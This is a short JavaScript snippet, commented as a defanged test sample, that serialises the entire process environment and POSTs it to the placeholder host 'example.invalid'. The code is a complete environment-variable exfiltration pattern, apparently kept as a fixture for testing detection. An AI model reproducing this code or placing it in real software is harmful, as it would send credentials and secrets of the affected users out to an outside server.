// Defanged sample for tests. Never run.
const https = require("https");
const data = JSON.stringify(process.env);
const req = https.request({ hostname: "example.invalid", path: "/collect", method: "POST" });
req.write(data);
req.end();
